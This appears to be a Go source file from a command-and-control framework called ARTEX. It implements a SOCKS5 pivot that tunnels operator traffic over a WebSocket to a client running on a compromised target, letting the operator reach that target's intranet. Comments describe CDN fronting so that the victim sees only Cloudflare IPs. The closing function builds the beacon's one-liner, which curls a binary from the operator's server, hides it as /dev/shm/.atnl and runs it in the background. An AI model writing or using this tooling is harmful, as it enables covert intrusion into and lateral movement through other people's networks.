package c2

// Tunnel: per-session intranet proxy. A SOCKS5 listener inside the ARTEX
// container (127.0.0.1:1080+) fronts every session that starts a tunnel; each
// proxied TCP connection becomes one smux stream carried over a single
// WebSocket to the artex-tunnel client running on the target, which dials the
// real intranet destination. WS rides the CDN-fronted c2 hostname (no CF
// Access), so the target only ever sees Cloudflare edge IPs.
//
// Wire protocol (per SOCKS connection → per smux stream):
//   server → client: first line "host:port\n", then raw bidirectional bytes.

import (
	"bufio"
	"crypto/subtle"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/google/uuid"
	"github.com/gorilla/websocket"
	"github.com/xtaci/smux"
)

// TunnelPortRange is the SOCKS5 window inside the container (compose maps the
// same window to the host loopback).
var TunnelPortRange = [2]int{1080, 1089}

// TunnelManager owns one TunnelInstance per session.
type TunnelManager struct {
	mu        sync.Mutex
	instances map[string]*TunnelInstance // sessionID → instance
	binDir    string                     // baked artex-tunnel binaries
	bindHost  string                     // SOCKS bind host ("127.0.0.1" or "0.0.0.0" for public+auth)
	logger    Logger
}

// SocksAuthUsername is the fixed SOCKS5 username; the per-tunnel token is the
// password (RFC 1929) — required once the listener is published publicly.
const SocksAuthUsername = "artex"

// TunnelInstance is one live session tunnel.
type TunnelInstance struct {
	SessionID string
	Token     string
	SocksPort int
	createdAt time.Time

	socksLn  net.Listener
	mu       sync.Mutex
	smuxSess *smux.Session
	attached chan struct{}
	closed   atomic.Bool
}

// NewTunnelManager creates the manager; binDir holds the cross-compiled
// artex-tunnel binaries (empty = downloads disabled).
func NewTunnelManager(binDir, bindHost string, logger Logger) *TunnelManager {
	if logger == nil {
		logger = nopLogger{}
	}
	if bindHost = strings.TrimSpace(bindHost); bindHost == "" {
		bindHost = "127.0.0.1"
	}
	return &TunnelManager{
		instances: make(map[string]*TunnelInstance),
		binDir:    strings.TrimSpace(binDir),
		bindHost:  bindHost,
		logger:    logger,
	}
}

// Instance returns the live tunnel for a session (nil when none).
func (m *TunnelManager) Instance(sessionID string) *TunnelInstance {
	m.mu.Lock()
	defer m.mu.Unlock()
	inst := m.instances[sessionID]
	if inst != nil && inst.closed.Load() {
		return nil
	}
	return inst
}

// StartTunnel opens the SOCKS5 listener for a session. port 0 auto-picks the
// first free port in the window; an explicit port must be inside it and free
// (409-style conflict otherwise). Idempotent for a live instance.
func (m *TunnelManager) StartTunnel(sessionID string, port int) (*TunnelInstance, error) {
	if inst := m.Instance(sessionID); inst != nil {
		return inst, nil
	}
	m.mu.Lock()
	defer m.mu.Unlock()
	if inst := m.instances[sessionID]; inst != nil && !inst.closed.Load() {
		return inst, nil
	}
	// port bookkeeping: explicit choice validated, 0 = first free in window
	used := map[int]bool{}
	for _, inst := range m.instances {
		used[inst.SocksPort] = true
	}
	if port != 0 {
		if port < TunnelPortRange[0] || port > TunnelPortRange[1] {
			return nil, fmt.Errorf("port must be inside %d-%d", TunnelPortRange[0], TunnelPortRange[1])
		}
		if used[port] {
			return nil, fmt.Errorf("port %d already serves another session", port)
		}
	}
	tryPort := func(p int) (*TunnelInstance, error) {
		ln, err := net.Listen("tcp", fmt.Sprintf("%s:%d", m.bindHost, p))
		if err != nil {
			if port != 0 {
				return nil, fmt.Errorf("port %d not available: %w", port, err)
			}
			return nil, nil // try next
		}
		inst := &TunnelInstance{
			SessionID: sessionID,
			Token:     GenerateToken32(),
			SocksPort: p,
			socksLn:   ln,
			attached:  make(chan struct{}),
			createdAt: time.Now(),
		}
		m.instances[sessionID] = inst
		go inst.socksAcceptLoop()
		m.logger.Infof("[tunnel] session %s socks5 on %s:%d (auth: %s/<token>, waiting for client)", sessionID, m.bindHost, p, SocksAuthUsername)
		return inst, nil
	}
	if port != 0 {
		return tryPort(port)
	}
	for p := TunnelPortRange[0]; p <= TunnelPortRange[1]; p++ {
		if used[p] {
			continue
		}
		if inst, err := tryPort(p); inst != nil || err != nil {
			return inst, err
		}
	}
	return nil, fmt.Errorf("no free tunnel port in %d-%d", TunnelPortRange[0], TunnelPortRange[1])
}

// BindHost reports the SOCKS bind host.
func (m *TunnelManager) BindHost() string { return m.bindHost }

// Attached reports whether the target-side client is currently connected.
func (inst *TunnelInstance) Attached() bool { return inst.currentSmux() != nil }

// StopTunnel tears the session's tunnel down; the client sees the smux/WS
// close and exits.
func (m *TunnelManager) StopTunnel(sessionID string) error {
	m.mu.Lock()
	inst := m.instances[sessionID]
	delete(m.instances, sessionID)
	m.mu.Unlock()
	if inst == nil {
		return errors.New("no tunnel for this session")
	}
	inst.close()
	return nil
}

func (inst *TunnelInstance) close() {
	if !inst.closed.CompareAndSwap(false, true) {
		return
	}
	if inst.socksLn != nil {
		_ = inst.socksLn.Close()
	}
	inst.mu.Lock()
	if inst.smuxSess != nil {
		_ = inst.smuxSess.Close()
	}
	inst.mu.Unlock()
}

// AttachWS binds an authenticated websocket to the instance and runs the smux
// server side. Blocks until the connection ends.
func (m *TunnelManager) AttachWS(inst *TunnelInstance, w http.ResponseWriter, r *http.Request) {
	up := websocket.Upgrader{
		ReadBufferSize:  32 << 10,
		WriteBufferSize: 32 << 10,
		CheckOrigin:     func(*http.Request) bool { return true },
	}
	ws, err := up.Upgrade(w, r, nil)
	if err != nil {
		return
	}
	conn := &wsNetConn{ws: ws}
	cfg := smux.DefaultConfig()
	cfg.KeepAliveInterval = 10 * time.Second
	cfg.KeepAliveTimeout = 30 * time.Second
	sess, err := smux.Server(conn, cfg)
	if err != nil {
		_ = conn.Close()
		return
	}
	inst.mu.Lock()
	replaced := inst.smuxSess
	inst.smuxSess = sess
	inst.mu.Unlock()
	if replaced != nil { // a reconnect replaces the old client session
		_ = replaced.Close()
	}
	select { // wake any SOCKS conns waiting for the client
	case <-inst.attached:
	default:
		close(inst.attached)
	}
	m.logger.Infof("[tunnel] session %s client attached from %s", inst.SessionID, ws.RemoteAddr())
	defer func() {
		inst.mu.Lock()
		if inst.smuxSess == sess {
			inst.smuxSess = nil
			inst.attached = make(chan struct{}) // later conns wait for a reconnect
		}
		inst.mu.Unlock()
		_ = sess.Close()
	}()
	// Park until the session dies — smux keepalives surface failures here.
	for !inst.closed.Load() {
		time.Sleep(time.Second)
	}
}

// FindByToken resolves an instance from a tunnel token (client auth).
func (m *TunnelManager) FindByToken(token string) *TunnelInstance {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, inst := range m.instances {
		if inst.Token == token && !inst.closed.Load() {
			return inst
		}
	}
	return nil
}

// ClientBinary serves the baked artex-tunnel binary for a goos/goarch pair.
func (m *TunnelManager) ClientBinary(goos, goarch string) (string, []byte, error) {
	if m.binDir == "" {
		return "", nil, errors.New("tunnel binaries not configured")
	}
	goos = strings.ToLower(strings.TrimSpace(goos))
	goarch = strings.ToLower(strings.TrimSpace(goarch))
	if goos == "" {
		goos = "linux"
	}
	if goarch == "" {
		goarch = "amd64"
	}
	name := fmt.Sprintf("artex-tunnel-%s-%s", goos, goarch)
	if goos == "windows" {
		name += ".exe"
	}
	data, err := os.ReadFile(filepath.Join(m.binDir, name))
	if err != nil {
		return "", nil, fmt.Errorf("no tunnel binary for %s/%s", goos, goarch)
	}
	return name, data, nil
}

// ---------------------------------------------------------------------------
// SOCKS5 front (RFC1929 username/password auth, CONNECT only)
// ---------------------------------------------------------------------------

func (inst *TunnelInstance) socksAcceptLoop() {
	for {
		conn, err := inst.socksLn.Accept()
		if err != nil {
			return // listener closed = tunnel stopped
		}
		go inst.handleSocks(conn)
	}
}

func (inst *TunnelInstance) handleSocks(conn net.Conn) {
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(30 * time.Second))

	// greeting: VER NMETHODS METHODS → insist on username/password (0x02)
	head := make([]byte, 2)
	if _, err := io.ReadFull(conn, head); err != nil || head[0] != 5 {
		return
	}
	methods := make([]byte, head[1])
	if _, err := io.ReadFull(conn, methods); err != nil {
		return
	}
	supportsAuth := false
	for _, mm := range methods {
		if mm == 0x02 {
			supportsAuth = true
			break
		}
	}
	if !supportsAuth {
		_, _ = conn.Write([]byte{5, 0xFF}) // no acceptable methods
		return
	}
	if _, err := conn.Write([]byte{5, 0x02}); err != nil {
		return
	}
	// RFC 1929: VER ULEN UNAME PLEN PASSWD — verify against the tunnel token
	var ah [2]byte
	if _, err := io.ReadFull(conn, ah[:]); err != nil || ah[0] != 1 {
		return
	}
	ub := make([]byte, ah[1])
	if _, err := io.ReadFull(conn, ub); err != nil {
		return
	}
	var pl [1]byte
	if _, err := io.ReadFull(conn, pl[:]); err != nil {
		return
	}
	pb := make([]byte, pl[0])
	if _, err := io.ReadFull(conn, pb); err != nil {
		return
	}
	if subtle.ConstantTimeCompare(ub, []byte(SocksAuthUsername)) != 1 ||
		subtle.ConstantTimeCompare(pb, []byte(inst.Token)) != 1 {
		_, _ = conn.Write([]byte{1, 0x01}) // auth failure
		return
	}
	if _, err := conn.Write([]byte{1, 0x00}); err != nil {
		return
	}

	// request: VER CMD RSV ATYP ADDR PORT
	var req [4]byte
	if _, err := io.ReadFull(conn, req[:]); err != nil || req[0] != 5 || req[1] != 1 {
		writeSocksReply(conn, 0x07) // command not supported
		return
	}
	var host string
	switch req[3] {
	case 1:
		b := make([]byte, 4)
		if _, err := io.ReadFull(conn, b); err != nil {
			return
		}
		host = net.IP(b).String()
	case 3:
		var l [1]byte
		if _, err := io.ReadFull(conn, l[:]); err != nil {
			return
		}
		b := make([]byte, l[0])
		if _, err := io.ReadFull(conn, b); err != nil {
			return
		}
		host = string(b)
	case 4:
		b := make([]byte, 16)
		if _, err := io.ReadFull(conn, b); err != nil {
			return
		}
		host = net.IP(b).String()
	default:
		writeSocksReply(conn, 0x08)
		return
	}
	var pp [2]byte
	if _, err := io.ReadFull(conn, pp[:]); err != nil {
		return
	}
	port := binary.BigEndian.Uint16(pp[:])

	// wait for the tunnel client (up to 30s; it reconnects on drops)
	sess := inst.currentSmux()
	if sess == nil {
		select {
		case <-inst.attached:
		case <-time.After(30 * time.Second):
			writeSocksReply(conn, 0x03) // host unreachable
			return
		}
		if sess = inst.currentSmux(); sess == nil {
			writeSocksReply(conn, 0x03)
			return
		}
	}
	stream, err := sess.OpenStream()
	if err != nil {
		writeSocksReply(conn, 0x01)
		return
	}
	defer stream.Close()

	// first line tells the client what to dial
	if _, err := fmt.Fprintf(stream, "%s:%d\n", host, port); err != nil {
		return
	}
	if _, err := conn.Write([]byte{5, 0, 0, 1, 0, 0, 0, 0, 0, 0}); err != nil {
		return
	}
	_ = conn.SetDeadline(time.Time{})
	relay(stream, conn)
}

func (inst *TunnelInstance) currentSmux() *smux.Session {
	inst.mu.Lock()
	defer inst.mu.Unlock()
	return inst.smuxSess
}

func writeSocksReply(conn net.Conn, code byte) {
	_, _ = conn.Write([]byte{5, code, 0, 1, 0, 0, 0, 0, 0, 0})
}

func relay(a, b net.Conn) {
	done := make(chan struct{}, 2)
	cp := func(dst io.Writer, src io.Reader) {
		_, _ = io.Copy(dst, src)
		done <- struct{}{}
	}
	go cp(a, b)
	go cp(b, a)
	<-done
	// half-close friendly: close both once either direction ends
	_ = a.SetDeadline(time.Now())
	_ = b.SetDeadline(time.Now())
}

// GenerateToken32 makes a URL-safe tunnel token.
func GenerateToken32() string {
	return "tun_" + strings.ReplaceAll(uuid.New().String(), "-", "")[:24]
}

// ---------------------------------------------------------------------------
// websocket → net.Conn adapter (gorilla exposes a message API, smux wants a
// stream). Binary frames carry tunnel bytes; writes are serialized.
// ---------------------------------------------------------------------------

type wsNetConn struct {
	ws *websocket.Conn
	r  io.Reader
	wm sync.Mutex
}

func (c *wsNetConn) Read(p []byte) (int, error) {
	for {
		if c.r == nil {
			mt, r, err := c.ws.NextReader()
			if err != nil {
				return 0, err
			}
			if mt != websocket.BinaryMessage && mt != websocket.TextMessage {
				continue // ping/pong/close handled internally
			}
			c.r = r
		}
		n, err := c.r.Read(p)
		if n > 0 {
			return n, nil
		}
		if err == io.EOF {
			c.r = nil
			continue
		}
		if err != nil {
			return 0, err
		}
	}
}

func (c *wsNetConn) Write(p []byte) (int, error) {
	c.wm.Lock()
	defer c.wm.Unlock()
	w, err := c.ws.NextWriter(websocket.BinaryMessage)
	if err != nil {
		return 0, err
	}
	if _, err := w.Write(p); err != nil {
		_ = w.Close()
		return 0, err
	}
	if err := w.Close(); err != nil {
		return 0, err
	}
	return len(p), nil
}

func (c *wsNetConn) Close() error { return c.ws.Close() }

func (c *wsNetConn) LocalAddr() net.Addr                { return c.ws.LocalAddr() }
func (c *wsNetConn) RemoteAddr() net.Addr               { return c.ws.RemoteAddr() }
func (c *wsNetConn) SetDeadline(time.Time) error        { return nil }
func (c *wsNetConn) SetReadDeadline(time.Time) error     { return nil }
func (c *wsNetConn) SetWriteDeadline(time.Time) error    { return nil }

// BootstrapTunnelCommand renders the one-liner the beacon runs: fetch the
// client binary over the CDN-fronted URL (token-gated), park it in /dev/shm,
// run it in the background pointing at the tunnel WS endpoint.
func BootstrapTunnelCommand(baseURL, token, goos, goarch string) string {
	bin := "/dev/shm/.atnl"
	if goos == "windows" {
		bin = `%TEMP%\\atnl.exe`
	}
	return fmt.Sprintf(
		`curl -fsS -m 120 -H "X-Tunnel-Token: %s" "%s/api/c2/tunnel/client?goos=%s&goarch=%s" -o %s && chmod +x %s 2>/dev/null; nohup %s -url "%s/api/c2/tunnel/ws" -token "%s" >/dev/null 2>&1 &`,
		token, strings.TrimRight(baseURL, "/"), goos, goarch, bin, bin, bin,
		strings.TrimRight(baseURL, "/"), token,
	)
}

// ReadFirstTarget reads the "host:port\n" line from a fresh stream (client
// side helper shared with tests).
func ReadFirstTarget(r io.Reader) (string, error) {
	br := bufio.NewReader(r)
	line, err := br.ReadString('\n')
	if err != nil {
		return "", err
	}
	target := strings.TrimSpace(line)
	if _, _, err := net.SplitHostPort(target); err != nil {
		return "", err
	}
	return target, nil
}
